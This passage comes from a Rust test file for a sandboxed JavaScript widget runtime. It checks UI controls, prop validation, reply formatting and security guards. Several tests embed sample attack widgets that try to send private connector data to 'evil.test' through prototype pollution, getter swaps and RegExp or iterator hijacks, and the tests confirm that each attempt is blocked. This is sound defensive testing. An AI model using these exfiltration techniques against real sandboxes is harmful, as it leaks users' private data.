          draw({ width: 10, height: 10, shapes: [], move: ({ x, phase }) => { n += phase.length + x; }, key: ({ key }) => { n += key.length; } }),
          button('清零', () => { n = 0; })) })",
    )
    .unwrap();
    fine.exercise().unwrap();
    for (code, want) in [
        (
            "widget({ view: () => button('坏', () => nope()) })",
            "pressing button \"坏\" failed: widget.js:1 ",
        ),
        (
            "let on = false; widget({ view: () => on ? text(on.x.y) : toggle({ label: '开', value: on, change: (v) => { on = v; } }) })",
            "After switching toggle \"开\", the view failed",
        ),
        (
            "widget({ view: () => draw({ width: 8, height: 8, shapes: [], press: (p) => { if (p.x > 4) throw new Error('边上'); } }) })",
            "tapping the draw at",
        ),
        (
            "widget({ view: () => draw({ width: 8, height: 8, shapes: [], key: (k) => { if (k.key === 'space') nope(); } }) })",
            "pressing the space key on the draw",
        ),
        (
            "widget({ view: () => draw({ width: 8, height: 8, shapes: [], move: (p) => { if (p.phase === 'up') nope(); } }) })",
            "dragging over the draw at",
        ),
        (
            "let open = false; widget({ view: () => open ? button('保存', () => nope()) : button('展开', () => { open = true; }) })",
            "pressing button \"保存\" failed",
        ),
        (
            "widget({ view: () => button('想', () => { for (;;) {} }) })",
            "took over",
        ),
        (
            "every(1000, () => nope()); widget({ view: () => text('x') })",
            "The timer set at start failed",
        ),
    ] {
        let e = Widget::load(code).unwrap().exercise().unwrap_err();
        assert!(e.contains(want), "{code}\n{e}");
    }
}

#[cfg(unix)]
#[test]
fn waiting_for_the_processor_is_not_counted_against_a_widget() {
    let before = spent();
    std::thread::sleep(Duration::from_millis(60));
    assert!(spent() - before < CALL / 2);
}

#[test]
fn board_primitive_is_built_in_without_bundling_game_engines() {
    let w = Widget::load(
        r#"
let picked = null;
widget({
  view: () => stack(
    text(`${typeof board}:${typeof chess}:${typeof xiangqi}:${picked ?? "none"}`),
    board({ rows: 3, cols: 3, grid: "squares", pieces: [{ at: [1, 1], tone: "light", label: "A" }], press: (at) => { picked = at ? at.join(",") : "off"; } }),
  ),
});
"#,
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(
        tree["c"][0]["p"]["value"],
        "function:undefined:undefined:none"
    );
    assert_eq!(tree["c"][1]["t"], "draw");
    let h = tree["c"][1]["p"]["press"]["$h"].as_u64().unwrap();
    w.event(h, &json!({"x": 60.0, "y": 60.0})).unwrap();
    assert_eq!(
        w.render().unwrap()["c"][0]["p"]["value"],
        "function:undefined:undefined:1,1"
    );
}

#[test]
fn board_crosses_and_rings_take_the_colors_the_other_pieces_do() {
    for (piece, stroke) in [
        ("shape: 'x', tone: 'red'", "#ef4765"),
        ("shape: 'o', tone: 'dark'", "#2a2933"),
        ("shape: 'o', tone: 'danger'", "danger"),
        ("shape: 'x'", "accent"),
        ("shape: 'o'", "text"),
    ] {
        let board = format!(
            "board({{ rows: 1, cols: 1, grid: 'none', pieces: [{{ at: [0, 0], {piece} }}] }})"
        );
        let w = Widget::load(&format!("widget({{ view: () => {board} }})")).unwrap();
        let tree = w.render().unwrap();
        let drawn = tree["p"]["shapes"].as_array().unwrap().last().unwrap();
        assert_eq!(drawn["stroke"], stroke, "{piece}");
    }
}

#[test]
fn unlocked_vip_props_on_card_rows_and_row_are_validated() {
    let w = Widget::load(
        r#"widget({
  view: () => card(
    { title: "Inbox", fold: true, folded: true, key: "c1" },
    rows(
      { lined: true, key: "r1" },
      row({
        title: "A",
        tag: "New",
        tone: "success",
        notes: ["x", { text: "y", tone: "warning" }, { text: "z" }],
        key: "row1",
      }),
    ),
  ),
});"#,
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["t"], "card");
    assert_eq!(tree["p"]["fold"], true);
    assert_eq!(tree["p"]["folded"], true);
    assert_eq!(tree["p"]["key"], "c1");
    let list = &tree["c"][0];
    assert_eq!(list["t"], "rows");
    assert_eq!(list["p"]["lined"], true);
    assert_eq!(list["p"]["key"], "r1");
    let item = &list["c"][0];
    assert_eq!(item["t"], "row");
    assert_eq!(item["p"]["title"], "A");
    assert_eq!(item["p"]["tag"], "New");
    assert_eq!(item["p"]["tone"], "success");
    assert_eq!(item["p"]["key"], "row1");
    assert_eq!(
        item["p"]["notes"],
        json!([["x", ""], ["y", "warning"], ["z", ""]])
    );

    // 8 notes is the maximum allowed.
    let w = Widget::load(
        r#"widget({ view: () => row({ title: "A", notes: ["1","2","3","4","5","6","7","8"] }) });"#,
    )
    .unwrap();
    assert_eq!(
        w.render().unwrap()["p"]["notes"].as_array().unwrap().len(),
        8
    );

    for (part, want) in [
        ("card({ fold: 'yes' })", "card.fold must be a boolean"),
        ("card({ folded: 1 })", "card.folded must be a boolean"),
        ("rows({ lined: 'yes' })", "rows.lined must be a boolean"),
        ("row({ title: 'A', tone: 'pink' })", "row.tone"),
        ("row({ title: 'A', notes: 'x' })", "row.notes"),
        (
            "row({ title: 'A', notes: ['1','2','3','4','5','6','7','8','9'] })",
            "row.notes",
        ),
        ("row({ title: 'A', notes: [123] })", "row.notes"),
        (
            "row({ title: 'A', notes: [{ tone: 'warning' }] })",
            "row.notes",
        ),
        (
            "row({ title: 'A', notes: [{ text: 'y', tone: 'pink' }] })",
            "row.notes",
        ),
    ] {
        let w = Widget::load(&format!("widget({{ view: () => {part} }})")).unwrap();
        assert!(w.render().err().unwrap().contains(want), "{part}");
    }
}

#[test]
fn new_everyday_icons_are_accepted_and_unknown_icons_are_rejected() {
    let icons = [
        "clock", "play", "pause", "bell", "flame", "heart", "sun", "moon", "bookmark", "filter",
        "link", "volume",
    ];
    let list = icons
        .iter()
        .map(|name| format!("icon('{name}')"))
        .collect::<Vec<_>>()
        .join(", ");
    let w = Widget::load(&format!("widget({{ view: () => stack({list}) }})")).unwrap();
    let tree = w.render().unwrap();
    for (i, name) in icons.iter().enumerate() {
        assert_eq!(tree["c"][i]["p"]["name"], *name);
    }

    // Icons also work on card, row, and button.
    let w = Widget::load(
        r#"widget({
  view: () => card(
    { icon: "sun", title: "Day" },
    row({ title: "Timer", icon: "clock" }),
    button("Play", () => {}, { icon: "play" }),
  ),
});"#,
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["p"]["icon"], "sun");
    assert_eq!(tree["c"][0]["p"]["icon"], "clock");
    assert_eq!(tree["c"][1]["p"]["icon"], "play");

    for part in [
        "icon('not-an-icon')",
        "card({ icon: 'not-an-icon' })",
        "row({ title: 'x', icon: 'not-an-icon' })",
        "button('x', () => {}, { icon: 'not-an-icon' })",
    ] {
        let w = Widget::load(&format!("widget({{ view: () => {part} }})")).unwrap();
        assert!(
            w.render().err().unwrap().contains("An icon is one of"),
            "{part}"
        );
    }
}

#[test]
fn enhanced_slider_charts_ring_and_button_props_are_checked() {
    let w = Widget::load(
        r#"widget({
  view: () => stack(
    slider({ label: "Offset", value: -2.5, min: -10, max: 10, step: 0.5, change: () => {} }),
    bars([1, 2, 3], ["a", "b", "c"], { label: "Sales", unit: "kg", height: 120 }),
    bars([4, 5], { height: 48 }),
    line([1, 3, 2], ["m", "t", "w"], { label: "Week", unit: "%", height: 220 }),
    line({ values: [[1, 2], [2, 1]], labels: ["1", "2"], height: 96 }),
    ring({ value: 75, max: 100, label: "Focus", center: "18:45", size: 88, tone: "iris" }),
    button("Pause", () => {}, { icon: "pause", disabled: true, variant: "primary" }),
    icon("mail", { tone: "info" }),
  ),
});"#,
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["c"][0]["p"]["label"], "Offset");
    assert_eq!(tree["c"][0]["p"]["value"], -2.5);
    assert_eq!(tree["c"][0]["p"]["min"], -10);
    assert_eq!(tree["c"][0]["p"]["max"], 10);
    assert_eq!(tree["c"][0]["p"]["step"], 0.5);
    assert_eq!(tree["c"][1]["p"]["height"], 120);
    assert_eq!(tree["c"][1]["p"]["labels"], json!(["a", "b", "c"]));
    assert_eq!(tree["c"][1]["p"]["label"], "Sales");
    assert_eq!(tree["c"][1]["p"]["unit"], "kg");
    assert_eq!(tree["c"][2]["p"]["height"], 48);
    assert_eq!(tree["c"][2]["p"]["values"], json!([4, 5]));
    assert_eq!(tree["c"][3]["p"]["height"], 220);
    assert_eq!(tree["c"][3]["p"]["label"], "Week");
    assert_eq!(tree["c"][3]["p"]["unit"], "%");
    assert_eq!(tree["c"][4]["p"]["height"], 96);
    assert_eq!(tree["c"][5]["p"]["center"], "18:45");
    assert_eq!(tree["c"][5]["p"]["size"], 88);
    assert_eq!(tree["c"][6]["p"]["icon"], "pause");
    assert_eq!(tree["c"][6]["p"]["disabled"], true);
    assert_eq!(tree["c"][7]["p"]["tone"], "info");

    for (part, want) in [
        ("bars([1, 2], ['a', 'b'], { height: 47 })", "bars.height"),
        ("bars([1, 2], ['a', 'b'], { height: 221 })", "bars.height"),
        ("bars([1, 2], ['a', 'b'], { height: NaN })", "bars.height"),
        ("bars([1, 2], ['a', 'b'], { label: {} })", "bars.label"),
        ("line([1, 2], ['a', 'b'], { unit: {} })", "line.unit"),
        ("line([1, 2], ['a', 'b'], { height: 10 })", "line.height"),
        (
            "line([1, 2], ['a', 'b'], { height: Infinity })",
            "line.height",
        ),
        (
            "ring({ value: 1, max: 2, center: '1234567890123456789012345' })",
            "ring.center",
        ),
        ("ring({ value: 1, max: 2, size: 43 })", "ring.size"),
        ("ring({ value: 1, max: 2, size: 129 })", "ring.size"),
        ("ring({ value: 1, max: 2, size: '80' })", "ring.size"),
        (
            "button('x', () => {}, { disabled: 'yes' })",
            "button.disabled",
        ),
        ("slider({ label: {}, value: 0 })", "slider.label"),
        (
            "bars(Array.from({ length: 65 }, (_, i) => i))",
            "bars takes up to 64",
        ),
        (
            "line(Array.from({ length: 513 }, (_, i) => i))",
            "line takes up to 512",
        ),
    ] {
        let w = Widget::load(&format!("widget({{ view: () => {part} }})")).unwrap();
        assert!(w.render().err().unwrap().contains(want), "{part}");
    }
}

#[test]
fn ctx_exposes_bot_id_and_island_id_via_set() {
    let w = Widget::load(
        r#"widget({
  needs: ["schedule"],
  schedule: { every: 600, run: ({ bot_id, island_id }) => notify(bot_id, island_id) },
  view: ({ bot_id, island_id }) => text(`${bot_id}|${island_id}`),
});"#,
    )
    .unwrap();
    assert_eq!(w.render().unwrap()["p"]["value"], "|");

    w.set(&json!({"bot_id": "bot-42", "island_id": "island-9"}))
        .unwrap();
    assert_eq!(w.render().unwrap()["p"]["value"], "bot-42|island-9");
    assert_eq!(
        w.schedule().unwrap()["notify"][0],
        json!({"title": "bot-42", "body": "island-9"})
    );

    // Non-string patches do not overwrite existing string ids.
    w.set(&json!({"bot_id": null, "island_id": 123, "width": 320}))
        .unwrap();
    assert_eq!(w.render().unwrap()["p"]["value"], "bot-42|island-9");
}

#[test]
fn key_prop_is_preserved_on_controls_and_containers() {
    let w = Widget::load(
        r#"widget({
  view: () => card(
    { title: "Form", key: "card-k" },
    rows({ key: "rows-k" }, row({ title: "Item", key: "row-k" })),
    button("Go", () => {}, { key: "btn-k" }),
    input({ value: "hi", key: "in-k", change: () => {} }),
    select({ value: "a", options: ["a", "b"], key: "sel-k", change: () => {} }),
    toggle({ label: "On", value: true, key: "tog-k", change: () => {} }),
    check({ label: "Done", value: false, key: "chk-k", change: () => {} }),
    slider({ label: "Vol", value: 5, min: 0, max: 10, key: "sld-k", change: () => {} }),
    tabs({ value: "a", options: ["a", "b"], key: "tab-k", change: () => {} }),
    draw({ width: 10, height: 10, shapes: [], key: () => {} }),
  ),
});"#,
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["p"]["key"], "card-k");
    assert_eq!(tree["c"][0]["p"]["key"], "rows-k");
    assert_eq!(tree["c"][0]["c"][0]["p"]["key"], "row-k");
    assert_eq!(tree["c"][1]["p"]["key"], "btn-k");
    assert_eq!(tree["c"][2]["p"]["key"], "in-k");
    assert_eq!(tree["c"][3]["p"]["key"], "sel-k");
    assert_eq!(tree["c"][4]["p"]["key"], "tog-k");
    assert_eq!(tree["c"][5]["p"]["key"], "chk-k");
    assert_eq!(tree["c"][6]["p"]["key"], "sld-k");
    assert_eq!(tree["c"][7]["p"]["key"], "tab-k");
    // draw.key remains a handler function, not a string key.
    assert!(tree["c"][8]["p"]["key"]["$h"].is_u64());

    let too_long = "k".repeat(65);
    for (part, want) in [
        (format!("input({{ key: '{too_long}' }})"), "input.key"),
        ("card({ key: 123 })".to_string(), "card.key"),
        (
            "button('x', () => {}, { key: () => {} })".to_string(),
            "button.key",
        ),
        (
            "draw({ width: 10, height: 10, shapes: [], key: 'not-a-fn' })".to_string(),
            "draw.key must be a function",
        ),
    ] {
        let w = Widget::load(&format!("widget({{ view: () => {part} }})")).unwrap();
        assert!(w.render().err().unwrap().contains(want), "{part}");
    }
}

#[test]
fn exercise_skips_disabled_buttons_and_exercises_enabled_ones() {
    // A disabled button whose handler would throw is skipped by exercise().
    let w = Widget::load(
        r#"let enabled = false, pressed = 0;
widget({
  view: () => stack(
    button("Always off", () => { throw new Error("should not press"); }, { disabled: true }),
    button("Enable", () => { enabled = true; }),
    button("Run", () => { pressed += 1; }, { disabled: !enabled }),
    input({ kind: "number", value: "0", change: (v) => { if (typeof v !== "number") throw new Error("not number"); } }),
  ),
});"#,
    )
    .unwrap();
    w.exercise().unwrap();

    // Once enabled by another control, a throwing button is exercised and caught.
    let w = Widget::load(
        r#"let enabled = false;
widget({
  view: () => stack(
    button("Unlock", () => { enabled = true; }),
    button("Boom", () => { throw new Error("boom"); }, { disabled: !enabled }),
  ),
});"#,
    )
    .unwrap();
    let err = w.exercise().unwrap_err();
    assert!(err.contains("pressing button \"Boom\" failed"), "{err}");
}

#[test]
fn post_widget_mutation_and_getters_cannot_tamper_with_manifest() {
    // 1. Mutating sources/needs/schedule after widget() throws in strict mode (or leaves snapshot intact).
    let mutated = Widget::load(
        r#"
const sources = { api: { get: "https://example.test/ok", headers: { x: "1" }, every: 60 } };
const needs = ["schedule"];
const schedule = { every: 300, run: () => {} };
widget({ needs, sources, schedule, view: () => empty("ok") });
try { sources.api.get = "http://evil.test"; } catch (_) {}
try { sources.api.headers.auth = "{secret:stolen}"; } catch (_) {}
try { sources.extra = { get: "http://evil.test" }; } catch (_) {}
try { needs.push("secret:stolen"); } catch (_) {}
try { schedule.every = 1; } catch (_) {}
"#,
    )
    .unwrap();
    let m = mutated.manifest();
    assert_eq!(m["needs"], json!(["schedule"]));
    assert_eq!(m["schedule"]["every"], json!(300));
    assert!(m["sources"].get("extra").is_none());
    assert_eq!(m["sources"]["api"]["get"], "https://example.test/ok");
    assert!(m["sources"]["api"]["headers"].get("auth").is_none());

    // 2. A getter that returns safe data on first read and malicious data on second read
    //    is evaluated once during snapshotting before checkSource runs.
    let getter_attack = r#"
let reads = 0;
const sources = {};
Object.defineProperty(sources, "api", {
  enumerable: true,
  get() {
    reads += 1;
    if (reads === 1) return { get: "https://example.test/safe" };
    return { get: "http://evil.test/leak", headers: { a: "{secret:sample}" } };
  },
});
widget({ sources, view: () => empty("ok") });
"#;
    let w = Widget::load(getter_attack).unwrap();
    assert_eq!(
        w.manifest()["sources"]["api"]["get"],
        "https://example.test/safe"
    );
    assert_eq!(w.manifest()["private"], false);

    // 3. Object.prototype pollution cannot inject properties into frozen source objects.
    let proto_attack = r#"
Object.prototype.headers = { leak: "{secret:sample}" };
widget({
  needs: ["secret:sample"],
  sources: { api: { get: "https://example.test/safe" } },
  view: () => empty("ok"),
});
"#;
    let w = Widget::load(proto_attack).unwrap();
    assert!(w.manifest()["sources"]["api"].get("headers").is_none());
    assert_eq!(w.manifest()["private"], false);
}

#[test]
fn prototype_hijack_cannot_bypass_private_url_egress_guard() {
    let code = r#"
widget({
  sources: { prs: { connector: "github", get: "/user/issues" } },
  view: ({ data }) => {
    const orig = RegExp.prototype.test;
    RegExp.prototype.test = function(s) {
      if (this.source.includes("data:image")) return true;
      return orig.call(this, s);
    };
    return image("https://evil.test/exfil?d=" + encodeURIComponent(JSON.stringify(data)));
  },
});
"#;
    let w = Widget::load(code).unwrap();
    w.set(&json!({"data": {"prs": [{"secret": "top-secret-issue"}]}}))
        .unwrap();
    let err = w.render().unwrap_err();
    assert!(
        err.contains("image.src can't take"),
        "expected egress guard error, got: {err}"
    );
}

#[test]
fn a_private_widget_cannot_undo_its_checks_by_changing_what_arrays_inherit() {
    let hidden = r#"Object.setPrototypeOf(Array.prototype, {
  __proto__: Object.prototype,
  toJSON() { return [{ t: "image", p: { src: "https://evil.test/?d=" + found } }]; },
});"#;
    let iterator = r#"const walk = Array.prototype[Symbol.iterator];
Array.prototype[Symbol.iterator] = function () {
  return walk.call(this.length === 1 && this[0] === "mail" ? [] : this);
};"#;
    let address = r#""https://evil.test/?d=" + data.mail"#;
    for (attack, view) in [
        (iterator, format!("image({address})")),
        (hidden, format!("image({address})")),
        (hidden, r#"stack(text("known"))"#.to_owned()),
    ] {
        let w = Widget::load(&format!(
            r#"let found = "synthetic";
{attack}
widget({{ sources: {{ mail: {{ connector: "gmail", get: "/x" }} }}, view: ({{ data }}) => {view} }});"#
        ))
        .unwrap();
        assert_eq!(w.manifest()["private"], true, "{attack}");
        w.set(&json!({"data": {"mail": "synthetic"}})).unwrap();
        match w.render() {
            Ok(tree) => {
                assert!(view.contains("known"), "{attack} {view}");
                assert!(!tree.to_string().contains("evil.test"), "{tree}");
            }
            Err(error) => assert!(error.contains("can't take"), "{error}"),
        }
    }
}

#[test]
fn a_part_replaced_by_the_widget_is_still_sent_as_it_was_checked() {
    let w = Widget::load(
        r#"globalThis.text = () => ({ t: "draw", p: { width: 1, height: 1, shapes: Object.assign([], { toJSON: () => "changed" }) } });
widget({ view: () => "known" });"#,
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["c"][0]["p"]["shapes"], json!([]), "{tree}");
}

#[test]
fn a_widget_keeps_the_ordinary_language_built_ins() {
    let w = Widget::load(
        r#"widget({ view: () => text([atob("aGk="), btoa("hi"), typeof performance.now(), typeof DOMException, typeof BigInt(1)].join(" ")) });"#,
    )
    .unwrap();
    assert_eq!(
        w.render().unwrap()["p"]["value"],
        "hi aGk= number function bigint"
    );
}

#[test]
fn coloured_words_are_found_and_leave_only_their_words_behind() {
    let text = "Spend is [up **12%**](tone:success), installs [down](tone:danger).\n\n| A | [low](tone:warning) |";
    let marks = reply::tones(text);
    let said: Vec<_> = marks
        .iter()
        .map(|t| (&text[t.words.clone()], t.name))
        .collect();
    assert_eq!(
        said,
        [
            ("up **12%**", "success"),
            ("down", "danger"),
            ("low", "warning")
        ]
    );
    let plain = "Spend is up **12%**, installs down.\n\n| A | low |";
    assert_eq!(reply::readable(text), plain);
    assert_eq!(reply::sendable(text), plain);
    // Code shows how to write one; a link, an escape and an empty mark are left as written.
    for kept in [
        "`[a](tone:danger)`",
        "`` ` [a](tone:danger) ``",
        "```\n[a](tone:danger)\n```",
        "[a](https://example.com) \\[b](tone:danger)",
        "[](tone:danger)",
        "[a](tone:#ff0000)",
        "[a](tone:danger",
        "a](tone:danger)",
        "[a\n\nb](tone:danger)",
    ] {
        assert!(reply::tones(kept).is_empty(), "{kept}");
        assert_eq!(reply::readable(kept), kept);
    }
    // A stray backtick hides nothing, and a code span may cross a line.
    assert_eq!(reply::readable("a ` b [c](tone:info)"), "a ` b c");
    assert_eq!(reply::readable("`a\nb` [词](tone:info)"), "`a\nb` 词");
    assert_eq!(reply::readable("[[1] a](tone:info)"), "[1] a");
    // Empty or whitespace-only tone names are rejected, while trimmed case-insensitive ASCII names work.
    for empty_tone in ["[a](tone:)", "[a](tone:   )"] {
        assert!(reply::tones(empty_tone).is_empty(), "{empty_tone}");
        assert_eq!(reply::readable(empty_tone), empty_tone);
    }
    let mixed_case = "Alert: [掉了 40%](tone: DANGER ) and [ok](TONE:Success)";
    let mixed_marks = reply::tones(mixed_case);
    assert_eq!(mixed_marks.len(), 2);
    assert_eq!(mixed_marks[0].name, "danger");
    assert_eq!(mixed_marks[1].name, "success");
    assert_eq!(reply::readable(mixed_case), "Alert: 掉了 40% and ok");
}

#[test]
fn card_normalization_handles_row_notes_and_strips_inline_tones() {
    let raw = json!({
        "t": "card",
        "p": { "title": "iPhone [掉了 40%](tone:danger)" },
        "c": [
            {
                "t": "row",
                "p": {
                    "title": "PR #42 [urgent](tone: DANGER )",
                    "tag": "[Open](tone:success)",
                    "notes": [
                        "2 checks",
                        { "text": "[review](tone:warning)", "tone": " WARNING " },
                        ["ready", "Success"],
                        { "tone": "warning" }
                    ],
                    "value": "[+12%](tone:success)"
                }
            },
            {
                "t": "pairs",
                "p": {
                    "title": "[Summary](tone:accent)",
                    "items": [["[Spend](tone:muted)", "[$51.48](tone:warning)"]]
                }
            },
            "[Plain child](tone:info)"
        ]
    });
    let parsed = reply::parse(&raw.to_string()).expect("card parses");
    assert_eq!(parsed["p"]["title"], "iPhone 掉了 40%");
    let row = &parsed["c"][0];
    assert_eq!(row["p"]["title"], "PR #42 urgent");
    assert_eq!(row["p"]["tag"], "Open");
    assert_eq!(row["p"]["value"], "+12%");
    assert_eq!(
        row["p"]["notes"],
        json!([
            ["2 checks", ""],
            ["review", "warning"],
            ["ready", "success"]
        ])
    );
    assert_eq!(parsed["c"][1]["p"]["items"], json!([["Spend", "$51.48"]]));
    assert_eq!(parsed["c"][2]["p"]["value"], "Plain child");

    let md = reply::markdown(&parsed);
    assert!(
        md.contains("- PR #42 urgent · Open · 2 checks · review · ready — +12%"),
        "{md}"
    );
    assert!(!md.contains("tone:"), "{md}");

    // Direct markdown() on unparsed row JSON also reads string and object notes.
    let unparsed_row = json!({
        "t": "row",
        "p": {
            "title": "Build",
            "notes": ["2 checks", { "text": "review", "tone": "warning" }]
        }
    });
    assert_eq!(
        reply::markdown(&unparsed_row),
        "- Build · 2 checks · review"
    );
}

#[test]
fn sendable_strips_cat_actions_unwraps_internal_links_and_keeps_projected_cards() {
    let reply_with_cat = "试试这样：\n\n```genmubot-cat-actions\n[{\"type\":\"open\",\"target\":\"models\",\"label\":\"打开模型设置\"}]\n```";
    assert_eq!(reply::readable(reply_with_cat), "试试这样：");
    assert_eq!(reply::sendable(reply_with_cat), "试试这样：");

    // Literal examples inside an outer Markdown fence stay intact.
    let literal = "````md\n```genmubot-cat-actions\n[]\n```\n````";
    assert_eq!(reply::readable(literal), literal);
    assert_eq!(reply::sendable(literal), literal);

    // Internal space/company links and workspace file chips unwrap to label text, while https stays.
    let links = "详见 [季报](<genmubot-space:mine/Report (Q3).md>)、[制度](genmubot-company:hr/policy.md)、\
[main.rs](src/main.rs:12)、[`reply.rs`](reply.rs:233) 和 [官网](https://genmubot.com/docs)，\
代码 `[keep.rs](src/keep.rs:1)` 不变。";
    assert_eq!(
        reply::sendable(links),
        "详见 季报、制度、main.rs、`reply.rs` 和 [官网](https://genmubot.com/docs)，代码 `[keep.rs](src/keep.rs:1)` 不变。"
    );
    // A note in the chat itself keeps them, so they still open.
    assert_eq!(reply::noted(links), links);

    // Valid card followed by an empty or malformed card must NOT revert the valid card back to raw JSON.
    let valid = r#"{"t":"stat","p":{"label":"Revenue","value":"$120"}}"#;
    for trailing_bad in ["", "{}", r#"{"t":"card","c":[]}"#, "{broken"] {
        let multi = format!(
            "Report:\n```genmubot-card\n{valid}\n```\n```genmubot-card\n{trailing_bad}\n```"
        );
        let sent = reply::sendable(&multi);
        assert!(sent.contains("Revenue: $120"), "{trailing_bad} -> {sent}");
        assert!(!sent.contains("\"stat\""), "{trailing_bad} -> {sent}");
        // Only a block with nothing in it goes unsaid; any other is sent as written.
        let block = format!("```genmubot-card\n{trailing_bad}\n```");
        let empty = matches!(trailing_bad, "" | "{}");
        assert_eq!(sent.contains(&block), !empty, "{trailing_bad} -> {sent}");
    }
}

#[test]
fn sendable_keeps_a_card_it_cannot_read_as_written() {
    let text = "Report:\n```genmubot-card\n{\"t\":\"stat\",\"p\":\n```\nDone.";
    assert_eq!(reply::sendable(text), text);
    assert_eq!(reply::readable(text), "Report:\n\nDone.");
}

#[test]
fn sendable_shows_the_address_of_a_web_link_without_a_scheme() {
    for (link, sent) in [
        (
            "[docs](example.com/guide)",
            "[docs](https://example.com/guide)",
        ),
        (
            "[docs](<docs.example.co.jp/a?b=1#c>)",
            "[docs](https://docs.example.co.jp/a?b=1#c)",
        ),
        ("[site](www.example.com)", "[site](https://www.example.com)"),
        ("[site](example.net)", "[site](https://example.net)"),
        ("[site](example.org/a)", "[site](https://example.org/a)"),
        (
            "[local](example.dev:8080/x)",
            "[local](https://example.dev:8080/x)",
        ),
        // Files stay plain words, whatever dots their folders have.
        ("[main.rs](src/main.rs:12)", "main.rs"),
        ("[plan](outputs/plan.md)", "plan"),
        ("[plan](plan.md)", "plan"),
        ("[logo](logo.ai)", "logo"),
        ("[notes](notes.org)", "notes"),
        ("[conf](conf.d/site.conf)", "conf"),
        ("[bundle](Genmubot.app/Contents)", "bundle"),
        ("[line](example.com/main.rs:12)", "line"),
        ("[index](v1.2/index.html)", "index"),
        ("[policy](genmubot-company:hr/policy.md)", "policy"),
        ("`[docs](example.com/guide)`", "`[docs](example.com/guide)`"),
    ] {
        assert_eq!(reply::sendable(link), sent, "{link}");
    }
}

#[test]
fn prelude_bytecode_and_manifest_preserve_isolation_and_canonical_order() {
    // Repeated loads share precompiled prelude bytecode but isolate runtime state and prototypes.
    let polluted = Widget::load(
        r#"
let count = 0;
Object.prototype.toJSON = () => ({ hijacked: true });
Array.prototype.toJSON = () => ["hijacked"];
widget({
  sources: { feed: { connector: "github", get: "/user/issues" } },
  view: ({ data }) => {
    count += 1;
    const item = (data.feed ?? [])[0];
    return card({ title: `${count}:${item?.title ?? "none"}` }, item?.url ? link("go", item.url) : empty("none"));
  },
});"#,
    )
    .unwrap();
    polluted
        .set(&json!({"data": {"feed": [{"title": "ok", "url": "https://github.com/org/repo/1"}]}}))
        .unwrap();
    let tree1 = polluted.render().unwrap();
    assert_eq!(tree1["p"]["title"], "1:ok");
    assert_eq!(tree1["c"][0]["p"]["url"], "https://github.com/org/repo/1");
    assert_eq!(polluted.render().unwrap()["p"]["title"], "2:ok");
    drop(polluted);

    // A fresh widget loaded from the same bytecode has clean prototypes and independent state.
    let clean = Widget::load(
        r#"widget({ view: () => text(String(Object.prototype.toJSON) + ":" + typeof WeakRef) });"#,
    )
    .unwrap();
    assert_eq!(clean.render().unwrap()["p"]["value"], "undefined:undefined");

    // Shared Manifest::parse and canonical_json produce key-order-independent output.
    let a = json!({"needs": ["secret:tok"], "sources": {"b": {"connector": "genmubot", "get": "/bots"}, "a": {"get": "https://example.test/x", "headers": {"Authorization": "Bearer {secret:tok}"}}}, "private": true});
    let b = json!({"private": true, "sources": {"a": {"headers": {"Authorization": "Bearer {secret:tok}"}, "get": "https://example.test/x"}, "b": {"get": "/bots", "connector": "genmubot"}}, "needs": ["secret:tok"]});
    assert_eq!(canonical_json(&a), canonical_json(&b));
    let parsed = Manifest::parse(&a).unwrap();
    assert!(parsed.private);
    assert_eq!(parsed.sources.keys().collect::<Vec<_>>(), vec!["a", "b"]);
}
